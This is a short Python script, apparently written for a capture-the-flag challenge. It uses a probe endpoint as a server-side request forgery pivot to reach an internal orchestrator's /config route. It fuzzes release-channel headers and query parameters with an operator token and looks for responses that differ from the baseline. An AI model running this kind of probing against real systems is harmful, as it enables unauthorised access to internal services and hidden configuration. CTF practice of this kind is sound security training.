import sys,time,json,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
B="http://20.207.193.56:8796"
OP=token("operator")
base=probe("http://orchestrator:9000/config", OP)[1]
print("baseline len",len(base),"tail",base[-120:],flush=True)
def call(body, headers=None):
    hdr={"Content-Type":"application/json","Cookie":"ct_session="+OP}
    if headers: hdr.update(headers)
    req=urllib.request.Request(B+"/api/probe", data=json.dumps(body).encode(), headers=hdr)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors="replace")
    except Exception as e: return -1, str(e)
print("== X-Release forwarded by probe? ==", flush=True)
for rel in ["continuum-2026.12-ga","continuum-2026.12-preview","continuum-2026.12-canary","continuum-2026.12-internal","continuum-2026.12-dev","continuum-2026.12-staging","preview","internal"]:
    st,b=call({"url":"http://orchestrator:9000/config"}, {"X-Release":rel})
    print("XREL-HDR",rel,"->",st,len(b),"SAME" if b.strip()==base.strip() else "DIFF", b[:150] if b.strip()!=base.strip() else "", flush=True)
    time.sleep(0.6)
print("== query params on orchestrator /config ==", flush=True)
for qn in ["release","channel","x-release","release_channel","rel","version","v","env","mode","preview"]:
    for val in ["continuum-2026.12-ga","continuum-2026.12-preview","preview","internal","canary"]:
        st,b=probe(f"http://orchestrator:9000/config?{qn}={val}", OP)
        same = b.strip()==base.strip()
        if not same:
            print("QP DIFF",qn,val,st,len(b),b[:200],flush=True)
        time.sleep(0.45)
print("DONE")
